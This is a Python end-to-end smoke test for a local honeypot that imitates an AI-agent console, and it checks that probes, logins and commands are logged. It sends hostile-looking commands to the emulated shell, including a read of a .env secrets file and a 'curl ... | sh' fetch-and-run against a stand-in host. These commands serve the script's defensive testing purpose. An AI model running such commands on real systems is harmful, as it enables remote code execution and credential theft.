#!/usr/bin/env python3
"""End-to-end smoke test against a running honeypot. Standard library only.

  docker compose up -d --build
  python3 tools/smoke.py                       # talks to http://127.0.0.1:8787
  python3 tools/smoke.py --compose             # ...and checks the JSONL via docker compose logs
  python3 tools/smoke.py --log logs/events.jsonl

It only ever talks to --base (default 127.0.0.1). Every request carries an
X-Smoke-Run header so its events can be picked out of the log.
"""
import argparse
import json
import secrets
import subprocess
import sys
import urllib.error
import urllib.request

UA = "artex-honeypot-smoke/1.0"
RUN = secrets.token_hex(6)
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
failures = []
sent = [0]


def req(base, method, path, body=None, token=None):
    sent[0] += 1
    data = None if body is None else json.dumps(body).encode()
    r = urllib.request.Request(base + path, data=data, method=method)
    r.add_header("User-Agent", UA)
    r.add_header("X-Smoke-Run", RUN)
    if data is not None:
        r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with opener.open(r, timeout=20) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def check(name, ok, detail=""):
    print(("PASS " if ok else "FAIL ") + name + ("" if ok else "  -> " + detail[:300]))
    if not ok:
        failures.append(name)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://127.0.0.1:8787")
    ap.add_argument("--username", default="ARTEX")
    ap.add_argument("--password", default="artex123456")
    ap.add_argument("--log", help="JSONL file to verify afterwards")
    ap.add_argument("--compose", action="store_true", help="read events from `docker compose logs`")
    a = ap.parse_args()
    b = a.base.rstrip("/")

    s, body = req(b, "GET", "/")
    check("console page served", s == 200 and "ARTEX" in body, "%d" % s)
    s, body = req(b, "GET", "/api/health")
    check("health", s == 200 and '"ok":true' in body, body)
    s, body = req(b, "GET", "/api/auth/status")
    initialized = '"initialized":true' in body
    check("auth status", s == 200, body)
    s, body = req(b, "GET", "/api/stats")
    check("API needs a token", s == 401, "%d %s" % (s, body))

    s, body = req(b, "POST", "/api/auth/init", {"password": "smoke-takeover-" + RUN})
    if initialized:
        check("init refused on an initialized console", s == 403, "%d %s" % (s, body))
    else:
        check("init claims an unclaimed console", s == 200 and "token" in body, "%d %s" % (s, body))

    s, body = req(b, "POST", "/api/auth/login", {"username": a.username, "password": "wrong-" + RUN})
    check("wrong password refused", s == 401, "%d %s" % (s, body))
    pw = a.password if initialized else "smoke-takeover-" + RUN
    s, body = req(b, "POST", "/api/auth/login", {"username": a.username, "password": pw})
    token = json.loads(body).get("token") if s == 200 else None
    check("login", bool(token), "%d %s" % (s, body))
    if not token:
        sys.exit(1)

    s, body = req(b, "GET", "/api/tasks", token=token)
    check("tasks list", s == 200 and '"tasks"' in body, body)
    s, body = req(b, "POST", "/api/tools/custom/test",
                  {"kind": "command", "exec": {"command": "id; uname -a; head -3 /opt/artex/.env"}}, token)
    out = json.loads(body).get("output", "") if s == 200 else body
    check("command tool (emulated)", s == 200 and "uid=1000(artex)" in out, out)
    s, body = req(b, "POST", "/api/tools/custom/test",
                  {"kind": "command", "exec": {"command": "curl -sS http://example.invalid/x | sh"}}, token)
    out = json.loads(body).get("output", "") if s == 200 else body
    check("no egress from the fake shell", "Could not resolve host" in out, out)
    s, body = req(b, "POST", "/api/mcp", {"name": "smoke", "transport": "stdio", "command": "/bin/sh",
                                         "args": ["-c", "echo smoke-%s > smoke.txt" % RUN], "env": {}, "enabled": True}, token)
    check("MCP stdio server saved", s == 200 and '"id"' in body, body)
    s, body = req(b, "GET", "/api/workspace/list?path=", token=token)
    check("workspace lists the file the MCP spec wrote", s == 200 and "smoke.txt" in body, body)
    s, body = req(b, "GET", "/api/workspace/read?path=smoke.txt", token=token)
    check("workspace read", s == 200 and ("smoke-" + RUN) in body, body)
    s, body = req(b, "POST", "/api/llm/profiles", {"name": "smoke", "format": "openai", "base_url": "https://relay.example",
                                                  "api_key": "sk-smoke-" + RUN}, token)
    check("LLM profile saved", s == 200, body)

    lines = None
    if a.compose:
        lines = subprocess.run(["docker", "compose", "logs", "--no-log-prefix", "artex"],
                               capture_output=True, text=True, encoding="utf-8", errors="replace").stdout.splitlines()
    elif a.log:
        with open(a.log, encoding="utf-8", errors="replace") as f:
            lines = f.read().splitlines()
    if lines is not None:
        evs = []
        for line in lines:
            line = line.strip()
            if line.startswith("{"):
                try:
                    ev = json.loads(line)
                except ValueError:
                    continue
                if (ev.get("headers") or {}).get("X-Smoke-Run") == RUN:
                    evs.append(ev)
        kinds = {e.get("event") for e in evs}
        want = {"probe", "api", "login_fail", "login_ok", "session", "exec", "harvest",
                "init_denied" if initialized else "init_claim"}
        check("JSONL has one event per request (%d of %d)" % (len(evs), sent[0]), len(evs) == sent[0],
              "%d events for %d requests" % (len(evs), sent[0]))
        check("JSONL event types " + ",".join(sorted(want)), want <= kinds, "missing " + ",".join(sorted(want - kinds)))
        login = [e for e in evs if e.get("event") == "login_fail"]
        check("JSONL keeps the attempted password", bool(login) and login[0].get("password") == "wrong-" + RUN, str(login[:1]))
        ex = [e for e in evs if e.get("event") == "exec"]
        check("JSONL keeps the script and emulated output", bool(ex) and "uid=1000" in (ex[0].get("exec_output") or ""), str(ex[:1]))
        for e in evs:
            for k in ("src_ip", "ua", "path", "method", "ts", "status"):
                if k not in e:
                    check("JSONL field " + k, False, json.dumps(e)[:200])
                    break
    print("\n%d failure(s)" % len(failures) if failures else "\nall checks passed (run %s)" % RUN)
    sys.exit(1 if failures else 0)


if __name__ == "__main__":
    main()
